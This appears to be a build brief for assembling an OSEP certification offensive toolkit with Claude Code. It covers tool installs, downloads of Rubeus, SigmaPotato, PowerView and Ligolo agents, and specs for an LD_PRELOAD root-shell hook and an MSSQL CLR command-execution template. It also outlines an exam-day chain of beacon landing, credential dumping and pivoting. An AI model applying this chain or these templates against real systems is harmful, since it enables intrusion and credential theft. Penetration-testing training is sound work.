# OSEP Toolkit Build Brief — For Claude Code

Use this file as context when working with Claude Code on your Kali machine.
Open Claude Code in your `AA-osep_toolkit_docker/` directory and paste the relevant
prompt for each task.

---

## Context: What Already Exists

The user has a working Docker-based OSEP toolkit at `~/Desktop/AA-osep_toolkit_docker/`.

**Already working:**
- Adaptix C2 server + client in Docker (built and tested)
- 24 payloads (shellcode runners, AMSI bypasses, AppLocker bypasses, CLM bypasses, VBA macros)
- Extension-Kit with ALL BOFs (see table below)
- Pre-compiled `.x64.o` BOF files in `docker/ext-kit-dist/_bin/`
- Payload encoder tools (AES encoder at payloads/encoders/aes_encoder.py)
- Build scripts: `build-all.sh`, `start-server.sh`, `start-client.sh`, `payload-shell.sh`
- SOCKS5 tunneling via Adaptix (reworked 2025, RFC-compliant)
- Test matrix with 24 payload tests (`tests/PAYLOAD_TESTS.md`)
- Lateral movement cheatsheet (`payloads/lateral_movement/lateral_movement_cheatsheet.md`)
- Ligolo-ng setup guide (`payloads/lateral_movement/ligolo_ng_setup.md`)
- AD attack chain guide (`payloads/ad_tools/SESSION6_GUIDE.md`)
- Custom PS tools: ps_psexec.ps1, ps_mimikatz_lsass.ps1, ps_mimikatz_sam.ps1, 
  ps_pass_the_hash.ps1, ps_dcsync.ps1

DO NOT recreate any of the above. They exist and work.

**What's missing (2 gaps — BOFs are NOT a gap, they're already in ext-kit):**

IMPORTANT: The Extension-Kit already includes Kerbeus-BOF, LDAP-BOF, SQL-BOF,
ADCS-BOF, DCSync-BOF, LSAdump, PrintSpoofer, potato-dcom, nbtscan, and more.
Loading `extension-kit.axs` gives you ALL of them. Do NOT clone separate repos.

1. Kali-side tools (NetExec, Certipy, Coercer, evil-winrm, bloodhound-python, etc.)
2. Windows binaries + PowerShell scripts to stage (SigmaPotato, Rubeus, PowerView, PowerUpSQL, etc.)

**Tunneling decision: Ligolo-ng PRIMARY for Kali tools. Adaptix SOCKS emergency-only.**

Two parallel paths — ZERO proxychains anywhere:

PATH 1 — Beacon-side (no tunneling needed):
  Run BOFs directly on beacon: hashdump, kerberoast, ldap get-users, sql xpcmd.
  BOF executes on target, results come back through C2. No tunnel required.

PATH 2 — Kali-side tools (Ligolo-ng, no proxychains):
  Upload Ligolo agent to pivot host → connects back to Kali → add TUN route.
  Now impacket, nxc, certipy, bloodhound-python, evil-winrm run NATIVELY.
  No proxychains prefix on any command. 20x faster scanning than SOCKS.

Adaptix SOCKS5 = emergency fallback ONLY (if Ligolo agent dies and you can't
re-upload). Use `socks start 1080` + `proxychains` as last resort.

Exam day workflow:
  1. Land beacon (AES hollowing) → Adaptix callback
  2. Run BOFs on beacon (privesc, cred dump, AD enum)
  3. Upload Ligolo agent to same host → `agent.exe -connect KALI:11601 -ignore-cert`
  4. On Kali: `sudo ip route add 172.16.X.0/24 dev ligolo` → subnet is "local"
  5. Run Kali tools natively: `nxc smb 172.16.X.0/24`, `certipy-ad find ...`
  6. New target? → Adaptix lateral BOF for beacon, OR impacket through Ligolo
  7. New subnet? → Upload Ligolo agent to next pivot, add second TUN + route

**Encryption: AES-256-CBC only.**
All payloads use AES-256-CBC with PBKDF2-SHA256. XOR runners exist in the kit
for course theory but are NOT used on exam day. Generate a fresh random password
per payload with: python3 -c "import secrets; print(secrets.token_urlsafe(16))"

---

## Folder Structure to Create

```
AA-osep_toolkit_docker/
├── docker/                          # (already exists)
│   ├── ext-kit-dist/                # (already exists — has ALL BOFs including
│   │                                #  Kerbeus, LDAP, SQL, ADCS, DCSync, LSAdump,
│   │                                #  PrintSpoofer, potato-dcom, nbtscan, etc.)
│   ├── scripts/                     # (already exists)
│   └── ...
├── tools/                           # NEW — everything needed beyond payloads
│   ├── windows/                     # pre-compiled Windows binaries to upload
│   │   ├── SigmaPotato.exe
│   │   ├── Rubeus.exe               # backup for Kerbeus-BOF
│   │   ├── Certify.exe              # backup for Certipy
│   │   ├── SharpHound.exe           # backup for bloodhound-python
│   │   └── ligolo-agent.exe         # PRIMARY tunneling agent
│   ├── linux/                       # Linux tools to stage on targets
│   │   ├── linpeas.sh
│   │   ├── pspy64
│   │   └── ligolo-agent-linux       # PRIMARY tunneling agent
│   ├── powershell/                  # PS scripts to upload/import
│   │   ├── PowerView.ps1
│   │   ├── PowerUpSQL.ps1
│   │   └── Powermad.ps1
│   └── templates/                   # ready-to-paste code templates
│       ├── ld_preload_hook.c        # Linux privesc template
│       └── clr_assembly.cs         # MSSQL CLR assembly template
├── scripts/                         # NEW — setup and utility scripts
│   ├── setup-kali-tools.sh          # installs all Kali-side tools
│   └── download-windows-tools.sh    # downloads pre-compiled Windows binaries
├── payloads/                        # (already exists — 24 payloads, ALL AES)
├── tests/                           # (already exists — PAYLOAD_TESTS.md)
└── CHEATSHEET.md                    # (will be built in a later prompt)
```

---

## Verified Repository URLs (all confirmed live, May 2026)

### Extension-Kit BOFs (ALREADY IN YOUR KIT — do not clone)

The following are already bundled in `docker/ext-kit-dist/` and loaded via
`extension-kit.axs`. You just need to load the script in Adaptix GUI:

| Module | .axs file | What it covers |
|--------|-----------|----------------|
| Kerbeus-BOF | `AD-BOF/Kerbeus-BOF/kerbeus.axs` | asktgt, asktgs, s4u, kerberoast, asreproast, ptt, klist, dump, tgtdeleg |
| LDAP-BOF | `AD-BOF/LDAP-BOF/LDAP.axs` | 40+ LDAP commands: get-users, get-computers, get-delegation, add-rbcd, set-password, add-groupmember, get-acl, get-writable, etc. |
| SQL-BOF | `AD-BOF/SQL-BOF/SQL.axs` | MSSQL: query, xpcmd, impersonate, links, clr, olecmd, smb, databases, tables, users |
| ADCS-BOF | `AD-BOF/ADCS-BOF/ADCS.axs` | certi_enum, certi_req, certi_auth, certi_shadow, certi_req_onbehalf |
| DCSync-BOF | loaded via `ad.axs` | dcsync-single, dcsync-all |
| Creds-BOF | `Creds-BOF/creds.axs` | hashdump, lsadump (SAM/secrets/cache), nanodump, askcreds, get-netntlm |
| Elevation-BOF | `Elevation-BOF/elevate.axs` | printspoofer, potato-dcom, getsystem_token, uac_sspi, uac_regshellcmd |
| LateralMovement-BOF | `LateralMovement-BOF/lateral.axs` | psexec, scshell, runas, token_steal, token_make, winrm |
| SAL-BOF | `SAL-BOF/sal.axs` | whoami, ipconfig, netstat, arp, routeprint, env, dir, privcheck |
| SAR-BOF | `SAR-BOF/sar.axs` | nbtscan, smartscan, taskhound, quser |
| RelayInformer | `AD-BOF/RelayInformer/RelayInformer.axs` | Relay attack surface: SMB, HTTP, LDAP, MSSQL signing checks |

### Windows Binaries (pre-compiled releases)

| Tool | Download URL | Purpose |
|------|-------------|---------|
| SigmaPotato | `https://github.com/tylerdotrar/SigmaPotato/releases/latest/download/SigmaPotato.exe` | SeImpersonate privesc (Win8-11, Server 2012-2022) |
| Rubeus | `https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Rubeus.exe` | Kerberos attacks (backup for Kerbeus-BOF) |
| Certify | `https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Certify.exe` | ADCS enumeration (backup for Certipy) |
| SharpHound | `https://github.com/SpecterOps/BloodHound-Legacy/raw/main/Collectors/SharpHound.exe` | AD collection (backup for bloodhound-python) |
| Ligolo-ng agent (Windows) | `https://github.com/nicocha30/ligolo-ng/releases/latest` — pick `ligolo-ng_agent_*_windows_amd64.zip` | PRIMARY tunneling agent — upload to pivot hosts |

### Linux Binaries

| Tool | Download URL | Purpose |
|------|-------------|---------|
| linpeas | `https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh` | Linux privesc enumeration |
| pspy64 | `https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64` | Process monitoring without root |
| Ligolo-ng agent (Linux) | `https://github.com/nicocha30/ligolo-ng/releases/latest` — pick `ligolo-ng_agent_*_linux_amd64.tar.gz` | PRIMARY tunneling agent — upload to Linux pivots |

### PowerShell Scripts

| Script | Download URL | Purpose |
|--------|-------------|---------|
| PowerView | `https://github.com/PowerShellMafia/PowerSploit/raw/master/Recon/PowerView.ps1` | AD enumeration |
| PowerUpSQL | `https://github.com/NetSPI/PowerUpSQL/raw/master/PowerUpSQL.ps1` | MSSQL enumeration + exploitation |
| Powermad | `https://github.com/Kevin-Robertson/Powermad/raw/master/Powermad.ps1` | Machine account creation for RBCD |

### Kali-Side Tools (install via apt/pip)

| Tool | Install command | Purpose |
|------|----------------|---------|
| Ligolo-ng | `sudo apt install -y ligolo-ng` | PRIMARY tunneling — TUN-based, no proxychains, native tool routing |
| NetExec | `sudo apt install -y netexec` | Replaces deprecated CrackMapExec |
| evil-winrm | `sudo gem install evil-winrm` | WinRM from Kali with PTH |
| Certipy | `pip install certipy-ad --break-system-packages` | ADCS attacks from Kali |
| Coercer | `pip install coercer --break-system-packages` | Forced auth (replaces SpoolSample) |
| bloodhound-python | `pip install bloodhound --break-system-packages` | AD enum from Kali (no upload needed) |
| Impacket | `sudo apt install -y python3-impacket impacket-scripts` | Full suite (psexec, wmiexec, mssqlclient, secretsdump, getTGT, getST, addcomputer, rbcd) |
| Hashcat | `sudo apt install -y hashcat` | Hash cracking |
| John | `sudo apt install -y john` | Hash cracking + ssh2john, ansible2john |

### Tools NOT to include (deliberately excluded)

| Tool | Reason |
|------|--------|
| nanorobeus | Redundant — Kerbeus-BOF in Extension-Kit covers everything |
| GodPotato | Redundant — SigmaPotato is its successor |
| CrackMapExec | Deprecated/abandoned — NetExec replaces it |
| Chisel | Redundant — Ligolo-ng is superior as backup tunneling |
| Custom C# PrintSpoofer | Unnecessary — SigmaPotato is pre-compiled and better |
| Custom C# SQL client | Unnecessary — impacket-mssqlclient replaces it |
| Custom C# fileless PsExec | Unnecessary — impacket-psexec works fine on OSEP exam |
| XOR-encoded payloads | Unnecessary — all payloads use AES-256-CBC |
| Invoke-Mimikatz.ps1 | Unnecessary — Extension-Kit has creds BOFs (hashdump, lsadump, nanodump) |
| Invoke-Rubeus.ps1 | Unnecessary — Extension-Kit has Kerbeus-BOF |
| Community BOF repos | Unnecessary — ALL are already bundled in Extension-Kit |

---

## Known Issues to Watch For

1. **LDAP-BOF + SMB/TCP linked agents**: When agents are linked via SMB or TCP pipe, Kerberos tickets and tokens stop working properly even after `klist purge` and `rev2self`. No fix exists. Use HTTP-connected agents for Kerberos BOF operations.

2. **Extension-Kit nanodump on ARM64**: Known build failure on ARM64/Apple Silicon. Other BOFs still build fine. Ignore if you hit this.

3. **SigmaPotato**: Use `SigmaPotato.exe "cmd /c whoami"` — arguments MUST be in quotes. Without quotes you get "Unexpected arguments" error.

4. **Certipy**: The pip package name is `certipy-ad`, not `certipy` (that's a different unrelated package).

5. **bloodhound-python**: The pip package name is `bloodhound`, not `bloodhound-python`.

6. **Extension-Kit loading**: Load `extension-kit.axs` via Script Manager. This loads ALL sub-modules including Kerbeus-BOF, LDAP-BOF, SQL-BOF, ADCS-BOF. You do NOT need to load individual .axs files.

7. **AES payloads**: Always generate a FRESH random password per payload. Never reuse. Command: `python3 -c "import secrets; print(secrets.token_urlsafe(16))"`

8. **Tunneling**: Primary = Ligolo-ng for ALL Kali-side tools (zero proxychains). Upload agent to pivot, create TUN on Kali, add route. Kali tools run natively. Emergency fallback = Adaptix SOCKS5 (`socks start 1080` + `proxychains`) if Ligolo agent dies. BOFs on beacon need NO tunneling at all — they execute on target directly.

---

## Prompt 1: Install Kali-Side Tools

Paste this into Claude Code after cd'ing into your `AA-osep_toolkit_docker/` directory:

```
Read the file CLAUDE_CODE_OSEP_BUILD_BRIEF.md in this directory for full context.

Task: Create and run `scripts/setup-kali-tools.sh` that installs all Kali-side 
tools listed in the brief. IMPORTANT: CHECK what's already installed FIRST.
For each tool, run its --help or --version before attempting install.
Only install what's actually missing. The script should:

1. CHECK then install via apt if missing: ligolo-ng, netexec, python3-impacket, 
   impacket-scripts, hashcat, john
2. CHECK then install via gem if missing: evil-winrm  
3. CHECK then install via pip if missing (with --break-system-packages): 
   certipy-ad, coercer, bloodhound
4. Also check if these are already present (they might be):
   - bloodhound (the GUI — may already be installed)
   - proxychains4 (needed for Adaptix SOCKS tunneling)
   - xfreerdp or rdesktop
   - python3-ldap3 (needed by some tools)
5. Print a summary table: tool name, status (already installed / newly installed / failed)

Make the script idempotent (safe to run multiple times).
After creating it, run it and fix any failures.
```

---

## Prompt 2: Download Windows + Linux + PowerShell Staging Tools

```
Read CLAUDE_CODE_OSEP_BUILD_BRIEF.md for context.

Task: Create and run `scripts/download-windows-tools.sh` that downloads all 
pre-compiled binaries and PowerShell scripts listed in the brief.

IMPORTANT: Before downloading, check if these files already exist anywhere on the 
system. Run: find / -name "PowerView.ps1" 2>/dev/null, same for PowerUpSQL.ps1, 
Powermad.ps1, Rubeus.exe, SharpHound.exe, etc. If found, COPY them to the 
tools/ directory instead of downloading. Report what was found vs downloaded.

Also check: the user already has a ligolo_ng_setup.md guide at 
payloads/lateral_movement/ligolo_ng_setup.md — don't recreate it, but DO 
download the latest agent binaries.

Create the folder structure:
- tools/windows/ — SigmaPotato.exe, Rubeus.exe, Certify.exe, SharpHound.exe,
  ligolo-agent.exe
- tools/linux/ — linpeas.sh, pspy64, ligolo-agent-linux
- tools/powershell/ — PowerView.ps1, PowerUpSQL.ps1, Powermad.ps1

Use wget with the exact URLs from the brief.
For GitHub releases with version numbers (Ligolo-ng), use the GitHub API
or /releases/latest redirect to find the download URL.
For .zip and .tar.gz files, extract them after download.
Make linpeas.sh and pspy64 executable (chmod +x).
Print file sizes at the end to confirm downloads aren't empty.
Print summary: found locally / downloaded fresh / failed for each file.

Also create tools/templates/ with two template files:

1. `ld_preload_hook.c` — LD_PRELOAD privilege escalation template.
   Hook geteuid() to call setuid(0) then return 0. When loaded via 
   LD_PRELOAD with a SUID binary, grants root shell.
   Include compilation command in header comment:
   gcc -shared -fPIC -o hook.so ld_preload_hook.c -ldl

2. `clr_assembly.cs` — MSSQL CLR assembly template.
   C# class library with [SqlProcedure] attribute that executes 
   a command via Process.Start and returns output via SqlContext.Pipe.
   Include the SQL to load it:
   CREATE ASSEMBLY cmd FROM 0x[hex] WITH PERMISSION_SET = UNSAFE;
```

---

## Prompt 3: Verify Everything

```
Run a full verification of the OSEP toolkit:

1. Check tools/windows/ — list all files with sizes, confirm none are 0 bytes
2. Check tools/linux/ — same
3. Check tools/powershell/ — same  
4. Check tools/templates/ — list templates
5. Check docker/ext-kit-dist/extension-kit.axs — confirm it exists and loads 
   ad.axs, ad-services.axs, creds.axs, elevate.axs, etc.
6. Confirm these .axs files exist inside ext-kit-dist:
   - AD-BOF/Kerbeus-BOF/kerbeus.axs
   - AD-BOF/LDAP-BOF/LDAP.axs  
   - AD-BOF/SQL-BOF/SQL.axs
   - AD-BOF/ADCS-BOF/ADCS.axs
   - Creds-BOF/creds.axs
   - Elevation-BOF/elevate.axs
7. Run: impacket-psexec --help (verify impacket works)
8. Run: nxc --help (verify netexec works)
9. Run: certipy-ad --help (verify certipy works)
10. Run: coercer --help (verify coercer works)
11. Run: bloodhound-python --help (verify bloodhound works)
12. Run: evil-winrm --help (verify evil-winrm works)
13. Run: ligolo-proxy --help (verify ligolo-ng proxy works)
14. Run: hashcat --version
15. Run: john --format=ssh (verify ssh2john chain works)

Print a final summary: PASS/FAIL for each item.
If anything failed, diagnose and fix it.
```

---

## After All 3 Prompts Complete

Come back to the Claude.ai chat for:
- **Master cheatsheet** (maps every Adaptix BOF + Kali command to exam scenarios)
- **Testing with Defender ON** (verify payloads work, verify BOFs load)
- **Challenge 1-8 attack methodology + exam strategy**

The cheatsheet needs web search access to verify current Adaptix command syntax,
which Claude Code doesn't have — that's why it's done in the chat.

## Quick Reference: What You Already Have (DO NOT REBUILD)

- 24 payloads (ALL use AES-256-CBC encryption, not XOR)
- Extension-Kit with ALL BOFs (Kerbeus, LDAP, SQL, ADCS, DCSync, LSAdump, etc.)
- Adaptix C2 server + client in Docker
- Ligolo-ng (PRIMARY tunneling for Kali tools — no proxychains, native routing)
- Adaptix SOCKS5 (emergency fallback only — requires proxychains)
- AES encoder (payloads/encoders/aes_encoder.py)
- Build scripts (build-all.sh, start-server.sh, start-client.sh)
- Payload test matrix (tests/PAYLOAD_TESTS.md)
